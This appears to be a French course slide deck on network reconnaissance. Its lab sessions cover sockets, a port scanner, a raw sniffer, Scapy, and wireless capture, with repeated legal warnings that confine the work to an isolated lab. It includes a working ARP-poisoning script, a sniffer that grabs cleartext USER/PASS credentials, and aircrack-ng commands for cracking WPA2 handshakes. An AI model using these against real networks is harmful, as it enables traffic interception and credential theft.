---
layout: section
breadcrumb: Reconnaissance
---

# Partie 3 — Reconnaissance

---
layout: default
breadcrumb: Reconnaissance
---

# Explorer le réseau, en six séances

- On voit d'abord le réseau tel que **Linux** le décrit.
- On redescend aux **sockets** pour comprendre une connexion.
- On écrit un **sniffer** à la main : « rien n'est magique ».
- Puis **Scapy** industrialise tout, et on finit sur le **sans-fil**.

<!--
Première étape de la kill chain : comprendre un réseau de l'intérieur, puis
construire ses propres outils Python pour le sonder, l'écouter et le
cartographier. Tout se passe sur le réseau isolé du labo.
Chaque séance se clôt par des exercices « À vous ».
-->

---
layout: statement
breadcrumb: Reconnaissance
---

# Ces outils ne visent que le labo

<!--
Avertissement légal d'ouverture. Sonder, écouter ou cartographier un réseau
qu'on n'a pas le droit de toucher est une tentative d'intrusion (Code pénal
art. 323-1, 323-7). Écouter le trafic d'autrui expose en plus à l'atteinte au
secret des correspondances. On le répète à chaque séance : le périmètre est le
réseau du laboratoire, et uniquement lui.
-->

---
layout: section
breadcrumb: Reconnaissance
---

# Séance 1 — Le réseau vu de Linux

---
layout: default
breadcrumb: Reconnaissance
---

# Adresses, réseaux, interfaces

```bash
ip addr          # les interfaces et leurs adresses IP
ip link          # l'état des interfaces (et les adresses MAC)
ip route         # par où sortent les paquets (la passerelle)
ip neigh         # la table ARP : les voisins connus (IP ↔ MAC)
```

<!--
Chaque machine a une ou plusieurs interfaces (filaire, Wi-Fi, boucle locale),
chacune avec une adresse IP (ex. 192.168.56.10) et une adresse MAC (l'identifiant
matériel de la carte). Le suffixe /24 indique la taille du réseau local :
192.168.56.0/24 regroupe les adresses de .1 à .254. Sous Ubuntu, ip remplace
l'ancienne commande ifconfig des livres. La table ARP (ip neigh) resservira :
c'est elle qu'un empoisonnement ARP vient corrompre (séance 5).
-->

---
layout: default
breadcrumb: Reconnaissance
---

# Qui écoute ? La commande `ss`

```bash
ss -tlnp     # TCP (-t), en écoute (-l), sans résoudre (-n), + programme (-p)
ss -tan      # toutes les connexions TCP, établies ou non
```

Un **port** ouvert est un service qui attend des connexions.

<!--
Revoir systemctl en partie 1 : un service en écoute, c'est un port ouvert.
ss liste ce qui écoute sur sa propre machine ; il remplace l'ancien netstat.
C'est la vue « de l'intérieur » ; le scanner de ports donnera la vue « de
l'extérieur ».
-->

---
layout: default
breadcrumb: Reconnaissance
---

# Le DNS : des noms vers des adresses

```bash
cat /etc/hosts         # correspondances locales, lues en priorité
cat /etc/resolv.conf   # le serveur DNS interrogé pour le reste
host serveur.labo      # résoudre un nom (paquet bind9-dnsutils)
dig serveur.labo       # la version détaillée
```

<!--
On tape des noms (serveur-rendu.studio), le réseau travaille avec des adresses
IP ; le DNS fait la traduction. Pour un attaquant, le DNS est une mine : les
noms de machines (sauvegarde, vpn, rendu) trahissent le rôle de chaque serveur.
-->

---
layout: default
breadcrumb: Reconnaissance
---

# Dresser la carte du labo

- `ip route` : le réseau local et la passerelle.
- `ip neigh` : les voisins déjà vus.
- Le scanner de ports de la partie 1 : les services ouverts.

**⚠️ Le scan actif n'est autorisé que sur le réseau du laboratoire ; il laisse des traces et déclenche les alarmes d'un défenseur.**

<!--
En croisant ces trois vues, on obtient une première carte : quelles machines,
quels services. C'est le point de départ de toute la suite. Un balayage de
réseau déclenche les alarmes d'un défenseur — ce qu'on apprendra justement à
détecter dans la partie Défense.
-->

---
layout: default
breadcrumb: Reconnaissance
---

# À vous

- Donnez l'IP, l'adresse MAC et la passerelle de votre VM ; quelle taille (`/xx`) a le réseau ?
- Listez les ports en écoute, imaginez le service de chacun ; démarrez SSH et vérifiez qu'un port apparaît.
- Ajoutez une correspondance dans `/etc/hosts` vers une cible du labo, vérifiez avec `host`.

<!--
Trois exercices pratiques sur la VM. Le deuxième relie à la partie 1 (SSH,
systemctl) : en démarrant le serveur SSH, un nouveau port doit apparaître dans
ss -tlnp.
-->

---
layout: section
breadcrumb: Reconnaissance
---

# Séance 2 — Les sockets en Python

---
layout: default
breadcrumb: Reconnaissance
---

# Qu'est-ce qu'une socket ?

Une **socket** est le point de contact d'un programme avec le réseau : une prise par laquelle il envoie et reçoit des octets.

Une connexion TCP, c'est **deux sockets** reliées, une de chaque côté.

<!--
C'est l'objet que toutes les bibliothèques réseau construisent par-dessus ; on
commence donc par lui. Image de la prise électrique / du téléphone : deux bouts
branchés l'un sur l'autre.
-->

---
layout: default
breadcrumb: Reconnaissance
---

# Un client TCP

```python
import socket

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)   # IPv4, TCP
s.connect(("192.168.56.10", 80))
s.sendall(b"GET / HTTP/1.1\r\nHost: cible\r\n\r\n")      # b"" : des octets
print(s.recv(4096).decode(errors="ignore"))
s.close()
```

<!--
AF_INET désigne IPv4, SOCK_STREAM désigne TCP. On envoie des octets (b"..."),
pas du texte : le réseau ne connaît que les octets. C'est le point qui surprend
le plus les débutants — insister dessus.
-->

---
layout: default
breadcrumb: Reconnaissance
---

# Un client UDP : on envoie sans garantie

```python
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)    # UDP
s.sendto(b"salut", ("192.168.56.10", 9999))
```

<!--
UDP n'établit pas de connexion : on envoie, sans garantie de réception. Un seul
changement par rapport au client TCP : SOCK_DGRAM au lieu de SOCK_STREAM, et
sendto au lieu de connect/sendall.
-->

---
layout: default
breadcrumb: Reconnaissance
---

# Un petit serveur TCP : on écoute

```python
serveur = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
serveur.bind(("0.0.0.0", 9999))      # toutes les interfaces, port 9999
serveur.listen()
client, adresse = serveur.accept()   # bloque jusqu'à une connexion
print("Connexion de", adresse)
client.sendall(b"Bonjour du serveur\n")
client.close()
```

<!--
Côté serveur, on écoute et on accepte les connexions entrantes. On vient de
reconstruire, en quelques lignes, ce que fait netcat (installé en partie 1) :
un bout parle, l'autre écoute. accept() bloque tant que personne ne se connecte.
-->

---
layout: default
breadcrumb: Reconnaissance
---

# Le scanner de ports, version Python

```python
def port_ouvert(cible, port):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(1)                  # ne pas attendre indéfiniment
    try:
        s.connect((cible, port))
        return True
    except (socket.timeout, ConnectionRefusedError, OSError):
        return False
    finally:
        s.close()
```

<!--
On reprend le scanner Bash de la partie 1, en plus solide. C'est le principe de
nmap : tenter une connexion et noter qui répond. nmap fait bien plus (identifie
le service et sa version, rapide et discret), mais on sait désormais ce qu'il
fait au fond. On boucle ensuite sur une liste de ports : [22, 80, 443, 3306, 8080].
-->

---
layout: default
breadcrumb: Reconnaissance
---

# À vous

- Lancez le serveur TCP, connectez-vous dessus (votre client ou `nc 192.168.56.10 9999`) ; affichez ce que le client envoie.
- Transformez le scanner pour balayer une **plage** de ports (1 à 100) avec `range` et compter les ouverts.
- Comparez votre scanner à `nmap` ; qu'apporte `nmap -sV` en plus ?

<!--
Le dernier exercice fait toucher du doigt ce que nmap ajoute (détection de
version avec -sV) par rapport à notre scanner minimal.
-->

---
layout: section
breadcrumb: Reconnaissance
---

# Séance 3 — Relais TCP et SSH

---
layout: default
breadcrumb: Reconnaissance
---

# Un relais TCP pour observer

```python
def relai(source, destination):
    while True:
        donnees = source.recv(4096)
        if not donnees:
            break
        print(donnees[:80])          # on observe au passage
        destination.sendall(donnees)
```

<!--
Un relais (proxy) se place entre un client et un serveur : il transmet les
octets dans les deux sens, et peut les afficher au passage. C'est l'outil de
base pour comprendre un protocole qu'on ne connaît pas. Schéma simplifié ici ;
la version complète relie écoute locale, connexion vers la cible et les deux
sens. La même idée, entre une victime et sa
passerelle, devient une attaque de l'homme du milieu — Scapy, séance 5.
-->

---
layout: default
breadcrumb: Reconnaissance
---

# SSH depuis Python : `paramiko`

```python
import paramiko

client = paramiko.SSHClient()
client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
client.connect("192.168.56.10", username="etudiant", password="motdepasse")

_, sortie, _ = client.exec_command("whoami && hostname")
print(sortie.read().decode())
client.close()
```

<!--
paramiko parle le protocole SSH ; on l'installe dans l'environnement virtuel
(source ~/venv-cyber/bin/activate ; pip install paramiko). En quelques lignes,
on exécute une commande sur une machine distante et on en lit le résultat. C'est
l'ossature d'un outil d'administration… ou de contrôle à distance, selon
l'intention — on retrouvera cette bascule dans la partie Post-exploitation.
-->

---
layout: default
breadcrumb: Reconnaissance
---

# Les tunnels SSH (notion)

SSH sait **transporter** une autre connexion dans son canal chiffré : c'est le *tunnel*.

Il permet d'atteindre un service inaccessible directement, en passant par une machine qui l'est.

<!--
On le mentionne ici seulement ; on l'emploiera au besoin plus tard. L'idée :
rebondir via une machine accessible pour atteindre ce qui ne l'est pas.
-->

---
layout: default
breadcrumb: Reconnaissance
---

# À vous

- Avec `paramiko`, connectez-vous à une cible du labo et affichez `uname -a` et `ip addr`.
- Expliquez en trois phrases pourquoi un relais qui affiche le trafic est inoffensif en clair, mais inutile sur HTTPS.

<!--
Le second exercice prépare la leçon défensive de la séance 5 : le chiffrement
rend le relais aveugle au contenu. À faire formuler avec leurs mots.
-->

---
layout: section
breadcrumb: Reconnaissance
---

# Séance 4 — Écrire un sniffer à la main

---
layout: statement
breadcrumb: Reconnaissance
---

# « Rien n'est magique »

<!--
C'est la séance la plus technique de la partie. L'objectif n'est pas de tout
retenir, mais de voir ce qu'il y a sous le capot avant d'utiliser Scapy, qui le
cache. On capture des paquets bruts et on décode un en-tête IP à la main.
-->

---
layout: default
breadcrumb: Reconnaissance
---

# Capturer, c'est écouter la carte réseau

Un **sniffer** demande à la carte réseau de lui livrer les paquets bruts, en-têtes compris.

**⚠️ Cela exige les droits root : on lance avec `sudo`.**

<!--
Pour voir le trafic des autres, il faut aussi un réseau qui le laisse passer.
tcpdump et wireshark (partie 1) font cela ; on va en écrire une version minimale
pour comprendre leur fonctionnement.
-->

---
layout: default
breadcrumb: Reconnaissance
---

# Une socket brute

```python
# capture les paquets ICMP (ceux de la commande ping)
sniffer = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
sniffer.bind(("0.0.0.0", 0))
sniffer.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)  # inclure l'en-tête IP

paquet = sniffer.recvfrom(65565)[0]      # un paquet brut
print(len(paquet), "octets reçus")
```

<!--
Comme on lit une socket brute, on lance le script avec les droits root. Piège
important : sudo n'utilise pas l'environnement virtuel ; on appelle donc
l'interpréteur de l'environnement explicitement :
sudo ~/venv-cyber/bin/python sniffer.py
-->

---
layout: default
breadcrumb: Reconnaissance
---

# Décoder l'en-tête IP avec `struct`

```python
import struct, socket

entete = paquet[0:20]
champs = struct.unpack("!BBHHHBBH4s4s", entete)   # ! = ordre réseau
source = socket.inet_ntoa(champs[8])              # 4 octets → "a.b.c.d"
destination = socket.inet_ntoa(champs[9])
print(f"{source} -> {destination}")
```

<!--
Un paquet n'est qu'une suite d'octets. struct la découpe selon le format d'un
en-tête IP (ses vingt premiers octets). Chaque lettre décrit un morceau : B un
octet, H deux octets, 4s quatre octets d'adresse. On vient de lire, à la main,
qui parle à qui sur le réseau — exactement ce que Wireshark affiche, en plus joli.
-->

---
layout: default
breadcrumb: Reconnaissance
---

# À vous

- Lancez le sniffer, faites un `ping` depuis une autre VM, affichez source et destination de chaque paquet.
- À l'aide du manuel, ajoutez l'affichage du champ **TTL** de l'en-tête IP.
- Pourquoi faut-il `sudo` ? Que se passe-t-il sans ?

<!--
Le TTL indique combien de routeurs le paquet peut encore traverser : bon
prétexte pour lire le manuel et retrouver sa position dans le format struct.
-->

---
layout: section
breadcrumb: Reconnaissance
---

# Séance 5 — Scapy : écouter, détourner, rejouer

---
layout: default
breadcrumb: Reconnaissance
---

# Scapy, le couteau suisse des paquets

```python
from scapy.all import sniff

def montrer(paquet):
    print(paquet.summary())

sniff(count=10, prn=montrer)             # capture 10 paquets et les résume
```

<!--
scapy fabrique, envoie, capture et décode des paquets en quelques mots : ce qui
nous a demandé une socket brute et struct tient maintenant en une ligne.
Installation dans le venv (pip install scapy), puis exécution avec les droits
root : sudo ~/venv-cyber/bin/python ecoute.py
-->

---
layout: default
breadcrumb: Reconnaissance
---

# Lire les identifiants qui passent en clair

```python
def chercher(paquet):
    if paquet.haslayer("Raw"):
        contenu = bytes(paquet["Raw"].load)
        if b"USER" in contenu or b"PASS" in contenu:
            print(contenu)

sniff(filter="tcp", prn=chercher, store=0)
```

**⚠️ Tout ce qui n'est pas chiffré est lisible.**

<!--
Certains vieux protocoles font transiter les identifiants en clair. La leçon est
pour le défenseur : c'est l'argument massue en faveur de HTTPS, SSH et des
protocoles chiffrés. On le constate sur le réseau du labo en filtrant la capture.
-->

---
layout: default
breadcrumb: Reconnaissance
---

# L'empoisonnement ARP

```python
from scapy.all import ARP, send

victime = "192.168.56.20"
passerelle = "192.168.56.1"

# on dit à la victime : « la passerelle, c'est MOI »
faux = ARP(op=2, pdst=victime, psrc=passerelle)
send(faux, loop=1, inter=2)              # répéter pour maintenir le mensonge
```

**⚠️ Cette attaque coupe ou détourne le trafic : strictement réservée au labo isolé (sinon art. 323-2).**

<!--
Pour écouter le trafic d'une autre machine sur un réseau commuté, l'attaquant
ment : de fausses réponses ARP font croire à la victime que SON adresse MAC est
celle de la passerelle. Le trafic de la victime passe alors par lui : l'homme du
milieu le plus classique. On apprendra à la détecter en partie Défense : une
passerelle dont l'adresse MAC change est un signal d'alarme (revoir ip neigh).
-->

---
layout: default
breadcrumb: Reconnaissance
---

# Relire une capture : les fichiers pcap

```python
from scapy.all import rdpcap

paquets = rdpcap("capture.pcap")
print(len(paquets), "paquets")
for p in paquets[:5]:
    print(p.summary())
```

<!--
tcpdump et Wireshark enregistrent le trafic dans un fichier pcap qu'on relit à
froid. Relire une capture faite pendant un incident est le pain quotidien de
l'analyse défensive.
-->

---
layout: default
breadcrumb: Reconnaissance
---

# À vous

- Capturez dix paquets avec Scapy en naviguant vers une cible du labo ; identifiez les protocoles.
- **En binôme :** l'un lance l'empoisonnement ARP, l'autre observe sa table `ip neigh` avant/après, puis vérifie le retour à la normale.
- Relisez un fichier pcap fourni et comptez les paquets par protocole.

<!--
Le deuxième exercice est encadré, en labo, sur une VM victime prévue à cet effet.
Faire observer concrètement le changement d'adresse MAC de la passerelle dans
ip neigh — c'est le signal que le défenseur traquera.
-->

---
layout: section
breadcrumb: Reconnaissance
---

# Séance 6 — Le sans-fil : Wi-Fi et Bluetooth

---
layout: statement
breadcrumb: Reconnaissance
---

# Uniquement le point d'accès dédié du labo

<!--
Avertissement d'ouverture de séance : capturer ou tester un autre réseau sans
fil, même « pour voir », est illégal (interception de correspondances, accès
frauduleux). Le cadre est ici encore plus strict que pour le réseau filaire.
-->

---
layout: default
breadcrumb: Reconnaissance
---

# Écouter l'air : le mode moniteur

Une carte Wi-Fi ordinaire ne lit que ce qui lui est adressé. Le **mode moniteur** la fait écouter tout l'air ambiant.

```bash
sudo airmon-ng start wlan0    # devient wlan0mon
```

<!--
Il faut une carte compatible mode moniteur.
TODO (enseignant) : prévoir une carte/clé Wi-Fi compatible mode moniteur par
poste (le mode moniteur ne marche pas avec toutes les puces). Vérifier le nom de
l'interface (wlan0) sur les machines de la salle, et confirmer que le point
d'accès dédié est bien en WPA2 pour l'exercice de capture de poignée de main.
-->

---
layout: default
breadcrumb: Reconnaissance
---

# Repérer les réseaux et les clients

```bash
sudo airodump-ng wlan0mon     # réseaux (BSSID, canal, chiffrement) + clients
```

<!--
C'est la reconnaissance sans fil : qui émet, sur quel canal, avec quel
chiffrement, et qui est connecté. On repère ainsi le point d'accès du laboratoire
et son canal, qu'on ciblera à la diapo suivante.
-->

---
layout: default
breadcrumb: Reconnaissance
---

# Capturer la poignée de main, puis la tester

```bash
# on se concentre sur un réseau précis et on enregistre
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture wlan0mon

# puis on teste la poignée de main contre une liste de mots
aircrack-ng -w wordlist.txt capture-01.cap
```

<!--
Quand un client se connecte à un réseau WPA2, il échange une poignée de main
(handshake) qui dépend du mot de passe. En la capturant, on teste des mots de
passe hors ligne. On retrouve exactement la logique du casseur de mots de passe
de la partie 2 : on ne déchiffre rien, on essaie des mots d'une liste et on
compare. D'où la même conclusion défensive : un mot de passe Wi-Fi long et non
deviné est la seule vraie protection.
-->

---
layout: default
breadcrumb: Reconnaissance
---

# Bluetooth (survol)

```bash
bluetoothctl           # puis « scan on » pour lister les appareils visibles
```

La simple **visibilité** d'un appareil est déjà une information.

<!--
Le Bluetooth se découvre de façon analogue, avec d'autres outils. Beaucoup
d'appareils restent détectables en permanence : c'est déjà une information pour
un attaquant (présence, type de matériel).
-->

---
layout: default
breadcrumb: Reconnaissance
---

# À vous

- Passez votre carte en mode moniteur, listez les réseaux visibles ; donnez BSSID, canal et chiffrement du point d'accès dédié.
- **TP encadré :** capturez une poignée de main WPA2 sur le réseau dédié, testez-la contre une liste contenant le bon mot ; rapprochez-la de la partie 2.
- Listez les appareils Bluetooth visibles autour de vous : en quoi la visibilité est-elle déjà une fuite ?

<!--
Le TP de capture WPA2 est conduit par l'enseignant, exclusivement sur le point
d'accès dédié. Bien refaire le lien avec le casseur de mots de passe de la
partie 2 : même démarche, essayer des mots d'une liste.
-->
